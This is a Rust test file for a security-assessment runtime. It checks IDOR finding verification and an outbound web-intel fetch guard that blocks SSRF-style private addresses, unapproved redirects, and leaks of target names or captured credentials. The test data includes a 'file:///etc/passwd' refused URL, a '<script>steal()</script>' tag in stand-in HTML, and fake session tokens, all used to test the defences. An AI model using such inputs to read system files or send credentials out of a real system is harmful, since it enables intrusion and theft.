                },
            )
            .unwrap();
    };

    // 1. #89 Acceptance #3: `GET` pos=400 (validates params before object lookup) vs neg=401 MUST NOT be killed by Gate B!
    propose(
        "f-89-400-diff-vs-401",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/orgs/{victim_uuid}/audit-export"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(400),
            expect_body_contains: Some(r#""field":"name""#.into()),
            expect_header_contains: None,
            negative_control_url: Some(format!("{origin}/v1/orgs/{victim_uuid}/audit-export")),
            negative_control_method: Some("GET".into()),
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: Some("path:2".into()),
            sentinel_object_id: None,
        },
    );
    let r_400_diff = broker
        .run_verification("verifier-1", None, "f-89-400-diff-vs-401")
        .await
        .unwrap();
    assert_eq!(
        r_400_diff.outcome,
        VerificationOutcome::Verified,
        "400 parameter-first handler vs 401 negative control must NOT be killed by Gate B! Summary: {}",
        r_400_diff.summary
    );

    // 2. #89 Acceptance #5: Query-param sentinel request on the wire preserves exact bytes (`sig=a%20b%2Fc~d&e=`)!
    seen_request_lines.lock().unwrap().clear();
    propose(
        "f-89-query-byte-exact",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/signed-lookup?orgId={victim_uuid}&sig=a%20b%2Fc~d&e="),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("ceo-signed@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: Some(format!(
                "{origin}/v1/signed-lookup?orgId=00000000-0000-4000-8000-000000000000&sig=a%20b%2Fc~d&e="
            )),
            negative_control_method: Some("GET".into()),
            negative_control_headers: auth_hdrs.clone(),
            negative_control_body: None,
            negative_control_must_not_contain: Some("ceo-signed@acme.test".into()),
            negative_control_must_not_contain_header: None,
            object_id_location: Some("query:orgId".into()),
            sentinel_object_id: Some("11111111-2222-4333-8444-555555555555".into()),
        },
    );
    let r_q_bytes = broker
        .run_verification("verifier-1", None, "f-89-query-byte-exact")
        .await
        .unwrap();
    assert_eq!(r_q_bytes.outcome, VerificationOutcome::Verified);
    let wire_lines = seen_request_lines.lock().unwrap().clone();
    let sentinel_line = wire_lines
        .iter()
        .find(|l| l.contains("11111111-2222-4333-8444-555555555555"))
        .expect("sentinel request must be sent on the wire");
    assert!(
        sentinel_line.contains("orgId=11111111-2222-4333-8444-555555555555&sig=a%20b%2Fc~d&e="),
        "Other query params on the wire must match positive request byte-for-byte! Got: {sentinel_line}"
    );

    // 3. #89 Acceptance #6: Out-of-bounds `object_id_location: "path:7"` returns `Inconclusive` with reason!
    propose(
        "f-89-oob-slot",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/skeleton-users/{victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("ceo-skeleton@acme.test".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: Some("path:7".into()),
            sentinel_object_id: None,
        },
    );
    let r_oob = broker
        .run_verification("verifier-1", None, "f-89-oob-slot")
        .await
        .unwrap();
    assert_eq!(
        r_oob.outcome,
        VerificationOutcome::Inconclusive,
        "Out-of-bounds object_id_location must return Inconclusive, not Falsified! Summary: {}",
        r_oob.summary
    );
    assert!(
        r_oob.summary.contains("object_id_location") && r_oob.summary.contains("path:7"),
        "Inconclusive summary must state invalid object_id_location reason! Got: {}",
        r_oob.summary
    );

    // 4. #89.5b: Legacy ledger entry with generic `"email"` needle hitting `200 {"id":null,"email":""}` skeleton
    //    returns `Inconclusive` (never falsely `Falsified`), and verifies once updated to victim-specific needle!
    propose(
        "f-89-legacy-weak-needle",
        FindingClass::BrokenAccessControl,
        VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/v1/skeleton-users/{victim_uuid}"),
            headers: auth_hdrs.clone(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("email".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: Some("path:2".into()),
            sentinel_object_id: None,
        },
    );
    let r_weak = broker
        .run_verification("verifier-1", None, "f-89-legacy-weak-needle")
        .await
        .unwrap();
    assert_eq!(
        r_weak.outcome,
        VerificationOutcome::Inconclusive,
        "Legacy generic 'email' needle on real IDOR with 200 skeleton must be Inconclusive, not Falsified! Summary: {}",
        r_weak.summary
    );

    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .store()
        .curate_finding_cas(
            rev,
            ActorRole::Curator,
            "curator-1",
            holmes_kernel::FindingCurationPatch {
                finding_id: "f-89-legacy-weak-needle".into(),
                verification: Some(VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/v1/skeleton-users/{victim_uuid}"),
                    headers: auth_hdrs,
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("ceo-skeleton@acme.test".into()),
                    expect_header_contains: None,
                    negative_control_url: None,
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: None,
                    negative_control_must_not_contain_header: None,
                    object_id_location: Some("path:2".into()),
                    sentinel_object_id: None,
                }),
                ..Default::default()
            },
        )
        .unwrap();
    let r_repaired = broker
        .run_verification("verifier-1", None, "f-89-legacy-weak-needle")
        .await
        .unwrap();
    assert_eq!(r_repaired.outcome, VerificationOutcome::Verified);

    srv.abort();
}

// ---------------------------------------------------------------------------
// #90: native web vulnerability-intel retrieval
// ---------------------------------------------------------------------------

/// One canned answer of the loopback stand-in that plays the public intel sources.
struct StandinRoute {
    path: &'static str,
    status: u16,
    content_type: &'static str,
    body: &'static str,
    location: Option<&'static str>,
}

/// Everything the stand-in was asked: `(request line, Host header, body)` and the full heads.
#[derive(Clone, Default)]
struct StandinLog {
    requests: Arc<std::sync::Mutex<Vec<(String, String, String)>>>,
    heads: Arc<std::sync::Mutex<Vec<String>>>,
}

impl StandinLog {
    fn len(&self) -> usize {
        self.requests.lock().unwrap().len()
    }

    fn request_lines(&self) -> Vec<String> {
        self.requests
            .lock()
            .unwrap()
            .iter()
            .map(|(line, _, _)| line.clone())
            .collect()
    }

    fn clear(&self) {
        self.requests.lock().unwrap().clear();
        self.heads.lock().unwrap().clear();
    }
}

async fn spawn_intel_standin(routes: Vec<StandinRoute>) -> (u16, StandinLog) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let log = StandinLog::default();
    let routes = Arc::new(routes);
    let task_log = log.clone();
    tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let (routes, log) = (routes.clone(), task_log.clone());
            tokio::spawn(async move {
                let mut raw = Vec::new();
                let mut buf = [0u8; 8192];
                let head_end = loop {
                    if let Some(at) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        break at + 4;
                    }
                    let Ok(n) = sock.read(&mut buf).await else {
                        return;
                    };
                    if n == 0 {
                        return;
                    }
                    raw.extend_from_slice(&buf[..n]);
                };
                let head = String::from_utf8_lossy(&raw[..head_end]).into_owned();
                let header = |name: &str| {
                    head.lines()
                        .filter_map(|l| l.split_once(':'))
                        .find(|(k, _)| k.eq_ignore_ascii_case(name))
                        .map(|(_, v)| v.trim().to_string())
                };
                let content_length = header("content-length")
                    .and_then(|v| v.parse::<usize>().ok())
                    .unwrap_or(0);
                while raw.len() < head_end + content_length {
                    let Ok(n) = sock.read(&mut buf).await else {
                        return;
                    };
                    if n == 0 {
                        return;
                    }
                    raw.extend_from_slice(&buf[..n]);
                }
                let request_line = head.lines().next().unwrap_or("").to_string();
                log.requests.lock().unwrap().push((
                    request_line.clone(),
                    header("host").unwrap_or_default(),
                    String::from_utf8_lossy(&raw[head_end..]).into_owned(),
                ));
                log.heads.lock().unwrap().push(head);
                let path = request_line.split(' ').nth(1).unwrap_or("");
                let route = routes.iter().find(|r| {
                    path == r.path
                        || path
                            .strip_prefix(r.path)
                            .is_some_and(|rest| rest.starts_with('?'))
                });
                let reply = match route {
                    None => "HTTP/1.1 404 Not Found\r\nContent-Type: text/plain\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string(),
                    Some(r) => {
                        let reason = match r.status {
                            200 => "OK",
                            301 => "Moved Permanently",
                            302 => "Found",
                            _ => "Status",
                        };
                        let mut head = format!(
                            "HTTP/1.1 {} {reason}\r\nContent-Type: {}\r\nContent-Length: {}\r\nConnection: close\r\n",
                            r.status,
                            r.content_type,
                            r.body.len()
                        );
                        if let Some(location) = r.location {
                            head.push_str(&format!("Location: {location}\r\n"));
                        }
                        format!("{head}\r\n{}", r.body)
                    }
                };
                let _ = sock.write_all(reply.as_bytes()).await;
            });
        }
    });
    (port, log)
}

/// A loopback HTTP proxy stand-in: records every request line it receives, answers 502.
async fn spawn_counting_proxy() -> (u16, Arc<std::sync::Mutex<Vec<String>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let hits = Arc::new(std::sync::Mutex::new(Vec::new()));
    let task_hits = hits.clone();
    tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let hits = task_hits.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let first = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                hits.lock().unwrap().push(first);
                let _ = sock
                    .write_all(
                        b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                    )
                    .await;
            });
        }
    });
    (port, hits)
}

fn intel_policy() -> BoundaryPolicy {
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    policy.web_intel.enabled = true;
    policy
}

fn intel_fetch(url: &str, focus: Option<&str>) -> WebFetchRequest {
    WebFetchRequest {
        url: url.into(),
        focus_topic: focus.map(str::to_string),
        intent_id: Some("intent-90".into()),
    }
}

async fn expect_denied(broker: &RuntimeBroker, req: WebFetchRequest) -> String {
    match broker.web_fetch(ActorRole::Worker, "worker-1", req).await {
        Err(RuntimeError::Denied(reason)) => reason,
        Err(other) => panic!("expected Denied, got {other:?}"),
        Ok(res) => panic!("expected Denied, got {res:?}"),
    }
}

fn gate_echo() -> ShellExecRequest {
    ShellExecRequest {
        command: "sh".into(),
        args: vec!["-c".into(), "echo gate-probe".into()],
        cwd: None,
        env: BTreeMap::new(),
        stdin: None,
        timeout_secs: 10,
        action_class: RiskActionClass::LocalAnalysis,
        target: None,
        intent_id: None,
        session_slot: None,
    }
}

fn mutating_post(origin: &str, query: &str) -> HttpProbeRequest {
    HttpProbeRequest {
        method: "POST".into(),
        url: format!("{origin}/mutate?{query}"),
        headers: BTreeMap::new(),
        body: Some("x=1".into()),
        timeout_secs: Some(5),
        intent_id: None,
        session_slot: None,
        follow_redirects: false,
        auth_role: None,
    }
}

fn set_policy(broker: &RuntimeBroker, edit: impl FnOnce(&mut BoundaryPolicy), reason: &str) {
    let state = broker.store().read_arc().unwrap();
    let mut policy = state.policy.clone();
    edit(&mut policy);
    broker
        .store()
        .update_policy(state.revision, policy, reason)
        .unwrap();
}

/// #90 acceptance matrix, runtime side of items 1, 2 (address checks, redirects), 5 and 7:
/// outbound guard with zero network, strict-public transport, redirect permissions, budget,
/// and the host-side execution gate after intel has been ingested.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn issue_90_web_intel_guard_transport_redirects_budget_and_exec_gate() {
    let temp = tempfile::tempdir().unwrap();
    let (target_origin, target_task) = spawn_mock_http_server().await;
    let (port, log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/guide",
            status: 200,
            content_type: "text/html",
            body: "<html><head><title>Guide</title><script>steal()</script></head><body><h1>Hardening guide</h1><p>Disable the admin console on production hosts.</p><p>Rotate the signing key after upgrading to 2.4.1.</p><noscript>noise</noscript></body></html>",
            location: None,
        },
        StandinRoute {
            path: "/old",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("/guide"),
        },
        StandinRoute {
            path: "/vuln/detail/CVE-2025-1234",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://vendor.example.org/advisory"),
        },
        StandinRoute {
            path: "/advisory",
            status: 200,
            content_type: "text/markdown",
            body: "# Vendor advisory\n\nFixed in 2.4.2.",
            location: None,
        },
        StandinRoute {
            path: "/advisories/GHSA-2222-3333-4444",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://vendor.example.org/patch"),
        },
        StandinRoute {
            path: "/patch",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("/patch/hop"),
        },
        StandinRoute {
            path: "/patch/hop",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://cdn.example.net/patch.diff"),
        },
        StandinRoute {
            path: "/to-target",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://app.acme-bank.test/admin"),
        },
        StandinRoute {
            path: "/to-private",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://intranet.example.org/x"),
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    let case_dir = temp.path().join("case");
    let broker = setup_broker(
        &case_dir,
        vec![
            TargetSpec::WebOrigin {
                origin: target_origin.clone(),
                notes: None,
            },
            TargetSpec::WebOrigin {
                origin: "https://app.acme-bank.test".into(),
                notes: None,
            },
            TargetSpec::Cidr {
                cidr: "10.0.0.0/8".into(),
                notes: None,
            },
        ],
        intel_policy(),
    );
    for host in ["nvd.nist.gov", "github.com", "vendor.example.org"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    broker.set_web_intel_test_dns("intranet.example.org", vec!["10.0.0.5".parse().unwrap()]);

    // URL normalization: the ledger spelling, the https upgrade, and what is never accepted.
    assert_eq!(
        canonical_intel_url("http://OSV.dev:80/a#frag").as_deref(),
        Some("https://osv.dev/a")
    );
    assert_eq!(
        canonical_intel_url("  https://github.com/x?y=1#z  ").as_deref(),
        Some("https://github.com/x?y=1")
    );
    for refused in [
        "ftp://github.com/x",
        "https://user:pw@github.com/x",
        "file:///etc/passwd",
        "github.com/x",
        "",
    ] {
        assert!(canonical_intel_url(refused).is_none(), "{refused}");
    }
    assert_eq!(
        normalize_intel_url("http://osv.dev/x", false)
            .unwrap()
            .as_str(),
        "https://osv.dev/x"
    );
    assert!(normalize_intel_url("https://u:p@osv.dev/", false).is_err());
    assert!(normalize_intel_url("file:///etc/passwd", true).is_err());
    let markdown = html_to_markdown(
        "<h1>T</h1><script>steal()</script><p>body &amp; soul</p><noscript>n</noscript>",
    );
    assert!(
        markdown.contains("# T") && markdown.contains("soul"),
        "{markdown}"
    );
    assert!(
        !markdown.contains("steal()") && !markdown.contains("noscript"),
        "{markdown}"
    );

    // Before any intel is ingested, neither the gate nor the write fallback is in force.
    broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            mutating_post(&target_origin, "before=1"),
        )
        .await
        .unwrap();

    // ---- matrix item 5: outbound guard, data-driven, over every field ----
    let reason = expect_denied(
        &broker,
        intel_fetch("https://github.com/acme-bank.test/deploy-scripts", None),
    )
    .await;
    assert!(
        reason.contains("`url`") && reason.contains("target domain"),
        "{reason}"
    );

    let reason = expect_denied(
        &broker,
        intel_fetch(
            "https://github.com/advisories",
            Some("app.acme-bank.test session handling"),
        ),
    )
    .await;
    assert!(
        reason.contains("`focus_topic`") && reason.contains("target host"),
        "{reason}"
    );

    // Percent-encoding and the `[.]` spelling do not get a target name past the guard.
    for url in [
        "https://github.com/search?q=app%2Eacme-bank%2Etest",
        "https://github.com/search?q=app[.]acme-bank[.]test",
        "https://github.com/10.0.0.0%2F8",
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, None)).await;
        assert!(
            reason.contains("must never leave the host"),
            "{url}: {reason}"
        );
    }

    // Credentials: from the vault, then from a captured wire exchange.
    let workspace = broker.store().workspace_dir();
    fs::create_dir_all(&workspace).unwrap();
    fs::write(
        workspace.join("auth_profiles.json"),
        r#"[{"id":"user_a","role":"user_a","header_name":"Authorization","header_value":"Bearer eyJhbGciOiJIUzI1NiJ9.user-a-session"}]"#,
    )
    .unwrap();
    let reason = expect_denied(
        &broker,
        intel_fetch(
            "https://github.com/search?q=eyJhbGciOiJIUzI1NiJ9.user-a-session",
            None,
        ),
    )
    .await;
    assert!(reason.contains("credential"), "{reason}");
    // Mixed case (a JWT is case-sensitive) and a percent-encoded spelling are both caught.
    for url in [
        "https://github.com/search?q=x&t=eyJhbGciOiJIUzI1NiJ9.user-a-session",
        "https://github.com/search?q=%65yJhbGciOiJIUzI1NiJ9.user-a-session",
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, None)).await;
        assert!(reason.contains("credential"), "{url}: {reason}");
    }
    broker
        .store()
        .store_artifact(
            ActorRole::Runtime,
            "http_request",
            "application/vnd.holmes.http+json",
            "GET https://app.acme-bank.test/login",
            br#"{"request":{"method":"GET"},"response":{"status":200,"headers":{"Set-Cookie":"sid=9f3acbe21d7e4b8061aa; Path=/"}}}"#,
        )
        .unwrap();
    let reason = expect_denied(
        &broker,
        intel_fetch("https://github.com/search?q=9f3acbe21d7e4b8061aa", None),
    )
    .await;
    assert!(reason.contains("credential"), "{reason}");

    assert_eq!(log.len(), 0, "a guard refusal must not reach the network");
    let state = broker.store().read_arc().unwrap();
    let refused: Vec<&ExecutionRecord> = state
        .executions
        .values()
        .filter(|r| r.tool == WEB_FETCH_TOOL)
        .collect();
    assert_eq!(refused.len(), 9);
    assert!(refused.iter().all(|r| r.status == ExecutionStatus::Denied
        && r.error.is_some()
        && r.intent_id.as_deref() == Some("intent-90")
        && r.artifact_hashes.is_empty()));
    assert!(!state.has_ingested_external_intel);
    drop(state);

    // ---- matrix item 5, the rest of the Case data: organization, discovered asset, program,
    //      addresses and networks (compared as values, whatever their spelling) ----
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .store()
        .update_targets(
            rev,
            vec![
                TargetSpec::Organization {
                    id: "org-90".into(),
                    name: "Northwind Traders".into(),
                    aliases: vec!["Globex".into()],
                    icp_or_asn: None,
                    notes: None,
                },
                TargetSpec::HostPort {
                    host: "192.168.10.5".into(),
                    port: Some(8443),
                    protocol: None,
                },
                TargetSpec::HostPort {
                    host: "2001:db8::1".into(),
                    port: None,
                    protocol: None,
                },
            ],
            Vec::new(),
            "#90 test: organization and internal hosts",
        )
        .unwrap();
    broker
        .store()
        .record_discovered_asset(
            ActorRole::Worker,
            "worker-1",
            holmes_kernel::DiscoveredAsset {
                id: "asset-90".into(),
                source_target_key: "https://app.acme-bank.test".into(),
                target: TargetSpec::WebOrigin {
                    origin: "https://cdn.northwind-cdn.test".into(),
                    notes: None,
                },
                confidence: holmes_kernel::AssetConfidence::Medium,
                attribution_evidence: "certificate name".into(),
                source: "crt.sh".into(),
                artifact_hashes: BTreeSet::new(),
                status: holmes_kernel::AssetPromotionStatus::Pending,
                discovered_by: "worker-1".into(),
                discovered_at_revision: rev,
                decision_reason: None,
            },
        )
        .unwrap();
    broker
        .store()
        .link_program(
            ActorRole::Operator,
            "operator",
            "northwind-2026",
            Some("黑曜石金融项目".into()),
            Vec::new(),
        )
        .unwrap();
    for (url, focus, field, category) in [
        (
            "https://github.com/search?q=Northwind+Traders+jwt",
            None,
            "url",
            "organization name",
        ),
        (
            "https://github.com/search?q=globex+jwt",
            None,
            "url",
            "organization alias",
        ),
        (
            "https://github.com/search?q=cdn.northwind-cdn.test",
            None,
            "url",
            "target host",
        ),
        (
            "https://github.com/search?q=northwind-2026",
            None,
            "url",
            "asset program id",
        ),
        (
            "https://github.com/search?q=黑曜石金融项目",
            None,
            "url",
            "asset program name",
        ),
        (
            "https://github.com/search?q=Northwind_Traders.jwt",
            None,
            "url",
            "organization name",
        ),
        (
            "https://github.com/search?q=app%2Eacme-bank%2Btest",
            None,
            "url",
            "target host",
        ),
        (
            "https://github.com/advisories",
            Some("192.168.10.5 admin console"),
            "focus_topic",
            "target address",
        ),
        (
            "https://github.com/search?q=10.1.2.3",
            None,
            "url",
            "target network",
        ),
        (
            "https://github.com/search?q=2001:0db8:0000:0000:0000:0000:0000:0001",
            None,
            "url",
            "target address",
        ),
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, focus)).await;
        assert!(
            reason.contains(&format!("`{field}`")) && reason.contains(category),
            "{url}: {reason}"
        );
    }
    // Data that identifies nobody else's Case is not refused.
    let state = broker.store().read_arc().unwrap();
    let guard = crate::web_intel::IntelGuard::build(&state, broker.store());
    for clean in [
        "Spring Boot 2.4.1 actuator CVE",
        "hardening guide for 203.0.113.9 and fd00::1",
        "trading platform jwt weakness",
        "version 1.2.3.4 release notes",
    ] {
        assert!(guard.violation("query", clean).is_none(), "{clean}");
    }
    drop(state);
    assert_eq!(log.len(), 0, "a guard refusal must not reach the network");

    // ---- a legitimate fetch: https upgrade, HTML to Markdown, focus excerpt, artifact ----
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/guide", Some("signing key")),
        )
        .await
        .unwrap();
    assert_eq!(res.url, "https://nvd.nist.gov/guide");
    assert_eq!(res.final_url, "https://nvd.nist.gov/guide");
    assert_eq!(res.status, 200);
    assert!(!res.cached && res.focused);
    assert!(res.markdown.contains("Rotate the signing key"));
    assert!(!res.markdown.contains("steal()") && !res.markdown.contains("noise"));
    let hash = res.artifact_hash.unwrap();
    let state = broker.store().read_arc().unwrap();
    let meta = &state.artifacts[&hash];
    assert_eq!(meta.media_type, WEB_INTEL_FETCH_MEDIA_TYPE);
    assert!(meta.label.starts_with("web_fetch "));
    let raw = broker.store().read_artifact(&hash).unwrap();
    let full = String::from_utf8_lossy(&raw);
    assert!(full.contains("Rotate the signing key") && !full.contains("steal()"));
    assert_eq!(state.web_fetches_used, 1);
    assert!(state.has_ingested_external_intel);
    drop(state);
    assert_eq!(log.request_lines(), vec!["GET /guide HTTP/1.1".to_string()]);
    assert_eq!(
        log.requests.lock().unwrap()[0].1,
        format!("127.0.0.1:{port}")
    );

    // Case-scoped cache: served from memory, still recorded and still counted.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/guide", None),
        )
        .await
        .unwrap();
    assert!(res.cached && !res.focused);
    assert_eq!(log.len(), 1);
    assert_eq!(broker.store().read_arc().unwrap().web_fetches_used, 2);

    // Same-host redirect: followed.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/old", None),
        )
        .await
        .unwrap();
    assert_eq!(
        (res.status, res.final_url.as_str()),
        (200, "https://nvd.nist.gov/guide")
    );
    assert!(res.cross_host_redirect.is_none());
    assert_eq!(
        log.request_lines()[1..],
        vec![
            "GET /old HTTP/1.1".to_string(),
            "GET /guide HTTP/1.1".to_string()
        ]
    );

    // ---- matrix item 2: cross-host redirect is returned, and grants exactly its location ----
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/vuln/detail/CVE-2025-1234", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(
        (redirect.status, redirect.location.as_str()),
        (302, "https://vendor.example.org/advisory")
    );
    assert!(redirect.location_allowed);
    assert_eq!(
        log.request_lines().last().unwrap(),
        "GET /vuln/detail/CVE-2025-1234 HTTP/1.1"
    );
    let reason = expect_denied(
        &broker,
        intel_fetch("https://vendor.example.org/other", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://vendor.example.org/advisory", None),
        )
        .await
        .unwrap();
    assert_eq!(res.status, 200);
    assert!(res.markdown.contains("Fixed in 2.4.2"));

    // A URL that was itself granted by a redirect never grants another hop, even across a
    // same-host redirect in between.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/advisories/GHSA-2222-3333-4444", None),
        )
        .await
        .unwrap();
    assert_eq!(
        res.cross_host_redirect.unwrap().location,
        "https://vendor.example.org/patch"
    );
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://vendor.example.org/patch", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(redirect.location, "https://cdn.example.net/patch.diff");
    assert!(!redirect.location_allowed);
    let state = broker.store().read_arc().unwrap();
    assert!(
        !state
            .allowed_intel_fetch_urls
            .contains("https://cdn.example.net/patch.diff")
    );
    assert!(
        state
            .derived_intel_fetch_urls
            .contains("https://vendor.example.org/patch")
    );
    drop(state);
    let reason = expect_denied(
        &broker,
        intel_fetch("https://cdn.example.net/patch.diff", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");

    // Redirects into the target estate or towards a private address grant nothing.
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/to-target", None),
        )
        .await
        .unwrap();
    let redirect = res.cross_host_redirect.unwrap();
    assert_eq!(redirect.location, "https://app.acme-bank.test/admin");
    assert!(!redirect.location_allowed);
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://github.com/to-private", None),
        )
        .await
        .unwrap();
    assert!(!res.cross_host_redirect.unwrap().location_allowed);
    assert_eq!(
        log.request_lines().last().unwrap(),
        "GET /to-private HTTP/1.1"
    );

    // ---- matrix item 2: address checks (allowlist widened so the transport is reached) ----
    set_policy(
        &broker,
        |policy| {
            policy.web_intel.fetch_allowed_hosts.extend(
                [
                    "192.168.1.5",
                    "intranet.example.org",
                    "mixed.example.org",
                    "nx-holmes-90.invalid",
                ]
                .map(str::to_string),
            );
        },
        "#90 test: widen the fetch allowlist to reach the address checks",
    );
    broker.set_web_intel_test_dns(
        "mixed.example.org",
        vec![
            "93.184.216.34".parse().unwrap(),
            "192.168.1.1".parse().unwrap(),
        ],
    );
    let reason = expect_denied(&broker, intel_fetch("https://192.168.1.5/", None)).await;
    assert!(
        reason.contains("'192.168.1.5' is a non-public address"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://intranet.example.org/", None)).await;
    assert!(
        reason.contains("resolved to non-public address 10.0.0.5"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://mixed.example.org/", None)).await;
    assert!(
        reason.contains("non-public address 192.168.1.1"),
        "{reason}"
    );
    let reason = expect_denied(&broker, intel_fetch("https://nx-holmes-90.invalid/", None)).await;
    assert!(reason.contains("did not resolve locally"), "{reason}");
    // An in-scope target is diverted to http_request rather than fetched.
    let reason = expect_denied(&broker, intel_fetch("https://10.0.0.7/", None)).await;
    assert!(reason.contains("in-scope target"), "{reason}");

    // ---- budget: ledger-folded, cached pages included ----
    let used = broker.store().read_arc().unwrap().web_fetches_used;
    set_policy(
        &broker,
        |policy| policy.web_intel.max_fetches_per_case = used,
        "#90 test: exhaust the fetch budget",
    );
    let reason = expect_denied(&broker, intel_fetch("https://nvd.nist.gov/guide", None)).await;
    assert!(reason.contains("budget"), "{reason}");
    assert_eq!(broker.store().read_arc().unwrap().web_fetches_used, used);
    set_policy(
        &broker,
        |policy| policy.web_intel.max_fetches_per_case = 48,
        "#90 test: restore the fetch budget",
    );

    // ---- matrix item 7: replaying the ledger restores every counter and permission ----
    let before = broker.store().read_arc().unwrap();
    let snapshot = (
        before.web_searches_used,
        before.web_fetches_used,
        before.allowed_intel_fetch_urls.clone(),
        before.derived_intel_fetch_urls.clone(),
        before
            .executions
            .values()
            .filter(|r| r.intel_usage.is_some())
            .count(),
    );
    assert_eq!(snapshot.4, 9);
    drop(before);
    let reopened_store = CaseStore::new(&case_dir);
    let reopened = reopened_store.read_arc().unwrap();
    assert_eq!(
        (
            reopened.web_searches_used,
            reopened.web_fetches_used,
            reopened.allowed_intel_fetch_urls.clone(),
            reopened.derived_intel_fetch_urls.clone(),
            reopened
                .executions
                .values()
                .filter(|r| r.intel_usage.is_some())
                .count(),
        ),
        snapshot
    );
    assert!(reopened.has_ingested_external_intel);
    drop(reopened);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let second = RuntimeBroker::new(reopened_store, ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_secs(10));
    second.set_web_intel_test_endpoint("vendor.example.org", &standin);
    let res = second
        .web_fetch(
            ActorRole::Worker,
            "worker-2",
            intel_fetch("https://vendor.example.org/advisory", None),
        )
        .await
        .unwrap();
    assert_eq!(res.status, 200);
    assert!(!res.cached, "the page cache is per process");
    let reason = expect_denied(
        &second,
        intel_fetch("https://vendor.example.org/other", None),
    )
    .await;
    assert!(reason.contains("fetch_allowed_hosts"), "{reason}");

    // ---- matrix item 1: write fallback and host-side execution gate after ingestion ----
    let mut rx = broker.subscribe();
    let broker_bg = broker.clone();
    let after_intel = mutating_post(&target_origin, "after=1");
    let paused = tokio::spawn(async move {
        broker_bg
            .http_request(ActorRole::Worker, "worker-1", after_intel)
            .await
    });
    let pending = loop {
        match rx.recv().await.unwrap() {
            RuntimeEvent::ApprovalPending { request, .. } => break request,
